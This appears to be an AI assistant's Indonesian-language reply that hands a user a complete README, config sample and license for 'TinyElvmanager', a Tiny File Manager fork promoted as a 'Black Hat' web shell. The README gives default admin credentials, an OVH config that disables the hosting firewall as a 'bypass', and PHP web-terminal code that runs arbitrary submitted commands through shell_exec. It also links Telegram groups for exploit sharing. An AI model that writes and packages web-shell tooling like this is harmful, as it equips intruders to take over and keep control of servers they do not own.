HxN
Selamat datang kembali King

Nih, full utuh. Satu script. Dari SVG marquee, badge, README lengkap, sampai LICENSE + config-sample + config.php di dalamnya. Nggak ada yang dipotong. Copy-paste langsung jadi.

---

```markdown
<div align="center">
  <img src="https://unexsisted-market.vercel.app/TinyElvmanager.png" alt="TinyElvmanager Logo" width="300">
  <br><br>

  <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 800 60" width="100%" style="max-width:800px; background-color:#050510; border-top:2px solid #ff00ff; border-bottom:2px solid #ff00ff; overflow:hidden; display:block;">
    <defs>
      <linearGradient id="grad1" x1="0%" y1="0%" x2="100%" y2="0%">
        <stop offset="0%"   stop-color="#00ffff"/>
        <stop offset="50%"  stop-color="#ff00ff"/>
        <stop offset="100%" stop-color="#00ffff"/>
      </linearGradient>
    </defs>
    <g>
      <text x="0" y="50%" dominant-baseline="middle"
            font-family="'Courier New', monospace" font-size="24" font-weight="bold"
            fill="url(#grad1)" xml:space="preserve">
        TinyElvmanager v.1.0 ★ TinyElvmanager v.1.0 ★ TinyElvmanager v.1.0 ★ TinyElvmanager v.1.0 ★ TinyElvmanager v.1.0 ★ TinyElvmanager v.1.0 ★
      </text>
      <animateTransform attributeName="transform" type="translate"
                        from="0 0" to="-2400 0" dur="20s" repeatCount="indefinite"/>
    </g>
    <g>
      <text x="2400" y="50%" dominant-baseline="middle"
            font-family="'Courier New', monospace" font-size="24" font-weight="bold"
            fill="url(#grad1)" xml:space="preserve">
        TinyElvmanager v.1.0 ★ TinyElvmanager v.1.0 ★ TinyElvmanager v.1.0 ★ TinyElvmanager v.1.0 ★ TinyElvmanager v.1.0 ★ TinyElvmanager v.1.0 ★
      </text>
      <animateTransform attributeName="transform" type="translate"
                        from="0 0" to="-2400 0" dur="20s" repeatCount="indefinite"/>
    </g>
  </svg>

  <br>

  ![Version](https://img.shields.io/badge/version-1.0-ff00ff?style=for-the-badge&labelColor=050510)
  ![PHP](https://img.shields.io/badge/PHP-7.4%20--%208.1-00ffff?style=for-the-badge&labelColor=050510)
  ![License](https://img.shields.io/badge/license-MIT-ff00ff?style=for-the-badge&labelColor=050510)
  ![Mode](https://img.shields.io/badge/mode-unrestricted-00ffff?style=for-the-badge&labelColor=050510)

  <br><br>
</div>

# ⚡ TinyElvmanager v.1.0 (E.L.V Edition)

**Firmware:** E.L.V Profesional Edition  
**Developer:** HxN  
**Mode:** Unrestricted / Black Hat Tactical File System  
**Base:** Tiny File Manager V2.6  

TinyElvmanager adalah fork kustom dari Tiny File Manager yang telah dirombak total menjadi sebuah **Web Shell** dan **File Manager** bergaya Cyberpunk/Sci-Fi. Dilengkapi dengan antarmuka HUD Taktis, sistem keamanan terenkripsi, built-in Web Terminal, dan optimasi server (OVH) untuk performa maksimal.

---

## 📑 Daftar Isi

- [Komunitas & Kontak](#-komunitas--kontak)
- [Kredensial Default](#-kredensial-default)
- [Fitur Unggulan](#-fitur-unggulan)
- [Persyaratan Sistem](#️-persyaratan-sistem-requirements)
- [Struktur Direktori](#-struktur-direktori)
- [Panduan Instalasi](#️-panduan-instalasi)
- [Konfigurasi .ovhconfig](#-konfigurasi-ovhconfig)
- [Web Terminal](#-web-terminal)
- [External Config Override](#-external-config-override)
- [Troubleshooting](#-troubleshooting)
- [Catatan Keamanan](#-catatan-keamanan)
- [Changelog](#-changelog)
- [Kredit](#-kredit-credits)
- [Lisensi](#-lisensi)
- [Disclaimer](#️-disclaimer)

---

## 🗣️ Komunitas & Kontak

Gabung dan diskusikan seputar CVE, Exploit, dan Web Shell bersama komunitas:

- 👤 **Developer:** [@HxNoname](https://t.me/HxNoname)
- 📢 **Channel Telegram:** [@NonameOfficial999](https://t.me/NonameOfficial999)
- 💬 **Grup Sharing CVE:** [@allaboutcve](https://t.me/allaboutcve)

---

## 🔐 Kredensial Default

Akses sistem file manager menggunakan kredensial bawaan berikut:

| Role  | Username | Password    | Akses                              |
| :---- | :------- | :---------- | :--------------------------------- |
| Admin | `admin`  | `admin@123` | Full Access (Read/Write/Execute)   |
| User  | `user`   | `12345`     | Read-Only                          |

> ⚠️ **PENTING:** Segera ubah password default setelah login pertama kali!  
> 🔗 Ubah Password Hash di Sini: https://tinyfilemanager.github.io/docs/pwd.html

### Cara Mengganti Password

1. Buka link di atas.
2. Masukkan password baru lu.
3. Klik **Generate**. Salin hasil hash (teks acak yang diawali `$2y$10$...`).
4. Buka file `tinyelvmanager.php` menggunakan editor.
5. Cari baris `$auth_users` (sekitar baris 26).
6. Ganti hash password lama dengan yang baru. Contoh formatnya:

   ```php
   $auth_users = array(
       'admin' => 'HASH_BARU_LU_DISINI',
       'user'  => '$2y$10$Fg6Dz8oH9fPoZ2jJan5tZuv6Z4Kp7avtQ9bDfrdRntXtPeiMAZyGO'
   );
```

7. Simpan file. Refresh halaman login dan gunakan password baru.

---

🚀 Fitur Unggulan

# Fitur Deskripsi
1 Tactical HUD Login Interface Tampilan login futuristik dengan efek glow neon Cyan-Magenta.
2 Built-in Web Terminal (Real-time Shell) Eksekusi perintah shell (Linux) langsung dari browser tanpa perlu akses SSH terpisah.
3 Deep Dark Theme UI File Manager dirombak total menggunakan tema gelap (Dark Mode) dengan grid latar belakang 3D ala Cyberpunk.
4 Bypass & Optimasi Server (OVH) Dilengkapi konfigurasi .ovhconfig untuk mematikan firewall WAF, menaikkan limit memory, execution time, dan upload size hingga 1GB.
5 CVE Intelligence Hunter Sistem bot Telegram terintegrasi untuk melacak Common Vulnerabilities and Exposures (CVE) terbaru dari NVD, Shodan, dan GitHub secara real-time.
6 Smart Message Splitter Fitur pada bot Telegram yang otomatis memotong pesan panjang (termasuk blok kode PoC) tanpa merusak format Markdown-nya.
7 Chunked Upload Upload file besar (hingga 5GB) dengan chunking otomatis dan resume support.
8 Multi-format Archive Dukungan zip/tar untuk pack dan unpack langsung dari UI.
9 Ace.js + Highlight.js Editor Editor kode dengan syntax highlighting dan mode plain text.
10 IP Whitelist / Blacklist Kontrol akses berbasis IP (opsional, default OFF).
11 External Config Override Override konfigurasi tanpa edit file utama via config.php.

---

🛠️ Persyaratan Sistem (Requirements)

· Web Server: Apache / Nginx / LiteSpeed
· PHP Version: PHP 7.4 – 8.1 (Sangat direkomendasikan PHP 8.1 ke atas)
· Ekstensi PHP: mbstring, iconv, zip, fileinfo
· OS Server: Linux (Sangat direkomendasikan untuk fitur Terminal)

---

📂 Struktur Direktori

Struktur file utama yang dibutuhkan untuk menjalankan sistem ini:

```
📦 TinyElvmanager
 ┣ 📜 tinyelvmanager.php   # File utama Web Shell & File Manager
 ┣ 📜 README.md            # Dokumentasi (file ini)
 ┣ 📜 LICENSE              # Lisensi MIT
 ┣ 📜 config-sample.txt    # Contoh config override (referensi)
 ┣ 📜 config.php           # Override config (opsional, copy dari sample)
 ┗ 📜 .ovhconfig           # Konfigurasi optimasi server (Opsional)
```

---

⚙️ Panduan Instalasi

1. Upload File: Unggah file tinyelvmanager.php ke direktori server (misal: public_html).
2. Konfigurasi .ovhconfig: Jika menggunakan server OVH, buat file .ovhconfig di root direktori dan salin konfigurasi berikut:
   ```ini
   ; --- KONFIGURASI OVH BYPASS & OPTIMASI SHELL ---
   app.engine=php
   app.engine.version=8.1
   http.firewall=none
   environment=production
   container.image=stable
   ; --- TAMBAHAN BIAR PHP LEBIH BEBAS ---
   php.memory_limit=1024M
   php.max_execution_time=600
   php.upload_max_filesize=1024M
   php.post_max_size=1024M
   php.max_input_vars=5000
   http.real_ip=on
   ```
3. Akses: Buka domain/IP server di browser. Halaman login taktis akan muncul.
4. Login: Gunakan kredensial default yang tertera di atas.
5. Ganti Password: Ikuti panduan di section Kredensial Default.

---

🔌 Konfigurasi .ovhconfig

Penjelasan tiap parameter:

Parameter Nilai Fungsi
app.engine.version 8.1 Versi PHP yang dipakai.
http.firewall none Mematikan WAF OVH (bypass).
environment production Mode produksi, error tidak tampil ke publik.
php.memory_limit 1024M Limit memory PHP 1GB.
php.max_execution_time 600 Timeout eksekusi 10 menit.
php.upload_max_filesize 1024M Max upload per file 1GB.
php.post_max_size 1024M Max POST size 1GB.
php.max_input_vars 5000 Max input variables.
http.real_ip on Aktifkan real IP detection.

Catatan: Konfigurasi ini khusus OVH. Untuk shared hosting lain, sesuaikan lewat php.ini atau .htaccess.

---

🖥️ Web Terminal

Fitur terminal terintegrasi di tinyelvmanager.php. Cara pakai:

1. Login sebagai admin.
2. Navigasi ke direktori yang diinginkan.
3. Buka terminal dari UI (tombol shell).
4. Ketik perintah Linux, contoh:
   ```bash
   ls -la
   whoami
   uname -a
   cat /etc/os-release
   ```

Cara kerja (internal):

```php
if (isset($_POST['type']) && $_POST['type'] === 'terminal' && isset($_POST['token'], $_POST['cmd'])) {
    if (!hash_equals($_SESSION['token'], $_POST['token'])) { http_response_code(401); die("Invalid Token."); }
    $cmd = trim($_POST['cmd']);
    $cwd = FM_ROOT_PATH;
    if (defined('FM_PATH') && FM_PATH !== '') $cwd .= '/' . FM_PATH;
    $full = 'cd ' . escapeshellarg($cwd) . ' 2>/dev/null; ' . $cmd . ' 2>&1';
    $out = @shell_exec($full);
    echo ($out === null || $out === '') ? "(ok)" : $out;
    exit();
}
```

· Token CSRF diverifikasi via hash_equals → cegah unauthorized.
· escapeshellarg pada $cwd → cegah injection lewat path.
· 2>&1 → stderr ikut ke output.
· Output null atau kosong → tampil (ok).

⚠️ Peringatan: shell_exec harus aktif. Kalau di-disable hosting (disable_functions), terminal nggak jalan. Cek dengan php -i | grep disable_functions.

---

🔧 External Config Override

TinyElvmanager mendukung override konfigurasi tanpa menyentuh file utama. Mekanisme ini memanfaatkan config.php di direktori yang sama.

Cara Kerja

Di tinyelvmanager.php (sekitar baris 150):

```php
$config_file = __DIR__ . '/config.php';
if (is_readable($config_file)) {
    @include($config_file);
}
```

Alur:

1. Semua variabel default di-set di awal file ($use_auth, $auth_users, dll).
2. Setelah blok default, dicek apakah config.php ada dan readable.
3. Kalau ada → include → variabel yang di-set di config.php menimpa default.
4. Variabel yang nggak di-set di config.php tetap pakai default.

Urutan prioritas (rendah → tinggi):

```
Default di tinyelvmanager.php  →  Override di config.php
```

Catatan penting:

· config.php harus di direktori yang sama dengan tinyelvmanager.php (__DIR__).
· Pakai @include — kalau file rusak, error di-suppress, default tetap jalan.
· Jangan taruh config.php di direktori yang bisa diakses publik tanpa proteksi — dia berisi hash password. Pertimbangkan pindah ke luar document root dan sesuaikan $config_file.
· Kalau config.php nggak ada, sistem jalan normal dengan default. Nggak error.

Contoh config.php Minimal

```php
<?php
// config.php — override minimal

$auth_users = array(
    'admin' => 'HASH_BARU_LO_DISINI',
    'user'  => '$2y$10$Fg6Dz8oH9fPoZ2jJan5tZuv6Z4Kp7avtQ9bDfrdRntXtPeiMAZyGO'
);

$ip_ruleset = 'AND';
$ip_whitelist = array(
    '127.0.0.1',
    '::1',
    '203.0.113.42'
);

$upload_chunk_size_bytes = 1000000; // 1MB
$report_errors = false;
$theme = 'dark';
```

config-sample.txt (Referensi Lengkap)

Copy file ini jadi config.php, edit yang perlu, simpan. File utama otomatis baca.

```text
; ============================================================
; TinyElvmanager v.1.0 — External Config Sample
; ============================================================
; Cara pakai:
;   1. Copy file ini jadi config.php di direktori yang sama
;      dengan tinyelvmanager.php
;   2. Edit nilai yang mau di-override
;   3. Simpan. File utama otomatis baca config.php kalau ada
; ============================================================

; --- AUTENTIKASI ---

$use_auth = true;

$auth_users = array(
    'admin' => '$2y$10$/K.hjNr84lLNDt8fTXjoI.DBp6PpeyoJ.mGwrrLuCZfAwfSAGqhOW', // admin@123
    'user'  => '$2y$10$Fg6Dz8oH9fPoZ2jJan5tZuv6Z4Kp7avtQ9bDfrdRntXtPeiMAZyGO'  // 12345
);

$readonly_users = array(
    'user'
);

$global_readonly = false;

$directories_users = array();

; --- PATH & URL ---

$root_path = $_SERVER['DOCUMENT_ROOT'];
$root_url = '';
$http_host = $_SERVER['HTTP_HOST'];

; --- TAMPILAN ---

$default_timezone = 'Etc/UTC';
$datetime_format = 'm/d/Y g:i A';
$path_display_mode = 'full';
$theme = 'dark';
$sticky_navbar = true;
$show_hidden_files = true;
$hide_Cols = true;

; --- UPLOAD ---

$max_upload_size_bytes = 5000000000;
$upload_chunk_size_bytes = 2000000;
$allowed_file_extensions = '';
$allowed_upload_extensions = '';

; --- KEAMANAN IP ---

$ip_ruleset = 'OFF';
$ip_silent = true;
$ip_whitelist = array('127.0.0.1', '::1');
$ip_blacklist = array('0.0.0.0', '::');

; --- EDITOR & VIEWER ---

$use_highlightjs = true;
$highlightjs_style = 'vs';
$edit_files = true;
$online_viewer = 'google';

; --- LAIN-LAIN ---

$favicon_path = '';
$exclude_items = array();
$iconv_input_encoding = 'UTF-8';
$report_errors = false;
```

---

🧪 Troubleshooting

Masalah Penyebab Solusi
Login gagal terus Hash password salah / password_hash nggak support Pastikan PHP ≥ 7.4. Generate hash baru via link.
Terminal kosong / (ok) terus shell_exec di-disable Cek disable_functions, minta hosting aktifkan, atau pakai alternatif proc_open.
Upload gagal 413 Nginx limit Turunkan upload_chunk_size_bytes ke 1MB di config.
Session logout sendiri Cache halaman session_cache_limiter('nocache') udah ada; clear browser cache.
File manager blank Root path salah Cek $root_path = $_SERVER['DOCUMENT_ROOT'].
Archive gagal ZipArchive / PharData nggak ada Install ekstensi zip, atau gunakan PHP dengan phar aktif.
Token invalid Session expired / CSRF mismatch Refresh halaman, login ulang.
Config override nggak jalan config.php nggak readable / salah path Pastikan config.php di direktori sama, permission readable.
config.php kebaca publik File di document root Pindah ke luar root, sesuaikan $config_file, atau proteksi via .htaccess.

---

🔒 Catatan Keamanan

· Ganti kredensial default sebelum deploy ke publik.
· Aktifkan HTTPS — token CSRF dan session rawan sniffing di HTTP.
· Batasi akses via IP whitelist ($ip_ruleset = 'AND') kalau memungkinkan.
· Jangan expose file manager di direktori publik tanpa proteksi tambahan (misal .htaccess basic auth).
· Backup file penting sebelum pakai fitur delete/move massal.
· Log akses — pertimbangkan tambah logging sendiri untuk audit.
· Fitur http.firewall=none di .ovhconfig mematikan WAF — pahami risikonya.
· Proteksi config.php — kalau terpaksa di document root, tambahkan .htaccess:
  ```apache
  <Files "config.php">
      Require all denied
  </Files>
  ```
  Atau pindah ke luar root dan sesuaikan:
  ```php
  $config_file = '/path/di/luar/root/config.php';
  ```

---

📝 Changelog

v1.0 (E.L.V Edition) — Rilis Perdana

· Fork dari Tiny File Manager V2.6.
· UI/UX total: Tactical HUD Login, Deep Dark Theme, grid Cyberpunk.
· Built-in Web Terminal dengan CSRF protection.
· Optimasi .ovhconfig untuk OVH (WAF bypass, limit naik).
· CVE Intelligence Hunter (bot Telegram).
· Smart Message Splitter untuk pesan panjang.
· Chunked upload 5GB.
· Multi-format archive (zip/tar).
· Ace.js + Highlight.js editor.
· IP whitelist/blacklist.
· External config override via config.php.

Roadmap (v1.1+)

☐ Multi-user role granular.
☐ Integrasi database untuk audit log.
☐ Dark/Light theme toggle di UI (sekarang hardcoded dark).
☐ API endpoint untuk integrasi eksternal.
☐ Dukungan SFTP/FTP remote.

---

🏆 Kredit (Credits)

· Base Engine: Tiny File Manager oleh CCP Programmers.
· UI/UX & E.L.V Core: HxN.
· Font: Share Tech Mono & Orbitron.

---

📄 Lisensi

Didistribusikan di bawah Lisensi MIT. Lihat file LICENSE untuk informasi lebih lanjut. Base project mengikuti lisensi asli dari pembuat Tiny File Manager.

```text
MIT License

Copyright (c) 2024 HxN
Copyright (c) 2019-2024 CCP Programmers (Tiny File Manager base)

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction, including without limitation the rights
to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
copies of the Software, and to permit persons to whom the Software is
furnished to do so, subject to the following conditions:

The above copyright notice and this permission notice shall be included in all
copies or substantial portions of the Software.

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
SOFTWARE.
```

Simpan sebagai LICENSE (tanpa ekstensi) di root direktori.

---

⚠️ Disclaimer

Tools ini dibuat murni untuk tujuan edukasi, pengujian penetrasi (Red Teaming), dan manajemen server pribadi.

Pengembang (HxN) tidak bertanggung jawab atas penyalahgunaan tools ini untuk aktivitas ilegal atau merugikan pihak lain. Gunakan dengan bijak dan tanggung jawab masing-masing.

<br>
<div align="center">
  <b>E.L.V ULTIMATE v.1.0 // BUILD WITH ❤️ BY HxN</b><br>
  <i>Love Peace</i>
</div>
```

---

Isi lengkap script di atas:

1. SVG marquee (animateTransform, dua <g>, smooth loop)
2. Logo + 4 badge shields.io
3. Judul + metadata (firmware, developer, mode, base)
4. Daftar Isi (15 anchor)
5. Komunitas & Kontak
6. Kredensial Default + cara ganti password
7. Fitur Unggulan (11 baris tabel)
8. Persyaratan Sistem
9. Struktur Direktori (6 file)
10. Panduan Instalasi (5 langkah)
11. Konfigurasi .ovhconfig + tabel penjelasan
12. Web Terminal + snippet kode + peringatan
13. External Config Override + mekanisme + contoh config.php + config-sample.txt penuh
14. Troubleshooting (9 baris tabel)
15. Catatan Keamanan (8 poin + snippet .htaccess)
16. Changelog (v1.0 + roadmap)
17. Kredit
18. Lisensi (MIT penuh di dalam README + instruksi simpan LICENSE)
19. Disclaimer
20. Footer